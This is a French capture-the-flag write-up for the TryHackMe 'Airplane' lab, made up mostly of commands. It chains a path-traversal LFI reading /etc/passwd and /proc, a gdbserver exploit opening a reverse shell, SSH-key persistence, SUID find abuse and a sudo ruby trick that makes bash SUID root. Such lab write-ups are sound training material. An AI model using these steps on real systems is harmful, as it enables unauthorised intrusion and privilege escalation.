#- Airplane - Write-up

## Informations générales

- Plateforme : TryHackMe
- Room : https://tryhackme.com/room/airplane
- Difficulté : Medium
- Type : CTF / Linux / AD-like host
- Thèmes : LFI, énumération `/proc`, exploitation gdbserver (RCE), SUID abuse, sudo/ruby wildcard, escalade multi‑utilisateurs jusqu’à root

---

## 1. Préparation & Enumération

### 1.1 /etc/hosts

```bash
echo "ROOM_IP airplane.thm" | sudo tee -a /etc/hosts
ping -c 2 airplane.thm
```

(Remplace `ROOM_IP` par l’IP THM actuelle.)

### 1.2 Scan des ports

```bash
rustscan airplane.thm -- -sC -sV -oA nmap_airplane
# ou
nmap -sC -sV -p- -oA nmap_airplane airplane.thm
```

Ports typiques : 22 (SSH), 6048, 8000 (HTTP).

---

## 2. Analyse du site web (port 8000)

### 2.1 Accès au site

```bash
firefox http://airplane.thm:8000/
```

L’URL utilise :

```text
http://airplane.thm:8000/?page=index.html
```

Le paramètre `page` laisse penser à une **LFI**.

### 2.2 Test LFI

```bash
curl "http://airplane.thm:8000/?page=../../../../etc/passwd"
```

Si le contenu de `/etc/passwd` s’affiche, la LFI est confirmée.

---

## 3. LFI + /proc pour trouver gdbserver

Objectif : identifier le process qui écoute sur `6048`.

### 3.1 /proc/net/tcp

```bash
curl "http://airplane.thm:8000/?page=../../../../proc/net/tcp"
```

Repère la ligne contenant le port `6048` (en hex) et note l’**inode**.

### 3.2 Associer inode ↔ PID via /proc

Pour chaque PID :

```bash
curl "http://airplane.thm:8000/?page=../../../../proc/<PID>/fd/0"   # à adapter
```

Les write‑ups utilisent un script Python pour automatiser la recherche de l’inode correspondante et finissent par trouver un process dont `cmdline` contient **gdbserver**.

### 3.3 Lecture de cmdline

```bash
curl "http://airplane.thm:8000/?page=../../../../proc/<PID>/cmdline"
```

On obtient quelque chose comme :

```text
/usr/bin/gdbserver:6048 /usr/local/bin/airplane
```

Donc : gdbserver écoute sur 6048 et est attaché au binaire `airplane`.

---

## 4. Exploitation gdbserver (RCE)

### 4.1 Test simple

```bash
nc airplane.thm 6048
# ou
gdb -q
(gdb) target extended-remote airplane.thm:6048
```

### 4.2 Exploit RCE

Utilise un PoC gdbserver (HackTricks ou script maison) pour obtenir un reverse shell :

```bash
python3 gdbserver_exploit.py airplane.thm 6048 YOUR_KALI_IP 4444
```

### 4.3 Listener

```bash
nc -nvlp 4444
```

Tu obtiens un shell sur la machine, typiquement en tant qu’utilisateur `hudson`.

---

## 5. Stabiliser le shell (clé SSH hudson)

### 5.1 Générer une clé SSH

```bash
ssh-keygen -t rsa -b 4096 -f pwn -N '' -C ''
```

### 5.2 Ajouter la clé à hudson

Sur le shell compromis :

```bash
mkdir -p /home/hudson/.ssh
echo 'CONTENU_DE_TA_pwn.pub' >> /home/hudson/.ssh/authorized_keys
chmod 700 /home/hudson/.ssh
chmod 600 /home/hudson/.ssh/authorized_keys
chown -R hudson:hudson /home/hudson/.ssh
```

### 5.3 Connexion SSH

```bash
ssh -i pwn hudson@airplane.thm
```

---

## 6. Escalade 1 – SUID vers autre user (ex. carlos)

### 6.1 Enum SUID

```bash
find / -perm -4000 -type f 2>/dev/null
```

Repère un binaire SUID appartenant à un autre user (par ex. `carlos`) :

```bash
ls -l /chemin/vers/binaire_suid
```

### 6.2 Exploit via GTFObins (exemple avec find)

```bash
/chemin/vers/find . -exec /bin/sh -p \; -quit
whoami   # devrait renvoyer carlos
```

Ensuite, ajoute ta clé SSH pour carlos :

```bash
mkdir -p /home/carlos/.ssh
echo 'CONTENU_DE_TA_pwn.pub' > /home/carlos/.ssh/authorized_keys
chmod 700 /home/carlos/.ssh
chmod 400 /home/carlos/.ssh/authorized_keys
chown -R carlos:carlos /home/carlos/.ssh

ssh -i pwn carlos@airplane.thm
```

---

## 7. Escalade 2 – sudo ruby (root)

Avec `carlos` :

```bash
sudo -l
```

Exemple de sortie :

```text
(ALL) NOPASSWD: /usr/bin/ruby /root/airplane.rb *
```

### 7.1 Script ruby malveillant

```bash
cat << 'EOF' > /tmp/pwn.rb
#!/usr/bin/ruby
system("chmod u+s /bin/bash")
EOF
chmod +x /tmp/pwn.rb
```

### 7.2 Abuser du wildcard

Depuis `/tmp` :

```bash
cd /tmp
sudo /usr/bin/ruby /root/airplane.rb ./pwn.rb
```

Après ça, `/bin/bash` est SUID root.

### 7.3 Shell root

```bash
bash -p
whoami
id
```

Tu es root.

---

## 8. Flags

### User flag(s)

Dans les homes des utilisateurs :

```bash
cat /home/hudson/user.txt
cat /home/carlos/user.txt
```

### Root flag

```bash
cat /root/root.txt
```

---

## 9. Résumé de la chaîne

1. /etc/hosts → `airplane.thm`.
2. Scan (22, 6048, 8000).
3. LFI via `?page=…` → lecture de `/etc/passwd`, `/proc/net/tcp`.
4. /proc → mapping port 6048 ↔ gdbserver.
5. Exploit gdbserver → shell `hudson`.
6. Clé SSH → accès stable à `hudson`.
7. SUID binaire → shell `carlos`.
8. `sudo` + wildcard sur script ruby → SUID bash.
9. `bash -p` → root → flags.

---

## Notes Obsidian

- Tags : `#TryHackMe` `#Linux` `#LFI` `#gdbserver` `#SUID` `#sudo` `#Ruby` `#PrivEsc` `#Pentest`
- Skills : enum web, LFI via `/proc`, exploitation gdbserver, persistance SSH, escalade multi‑utilisateurs, wildcard abuse.
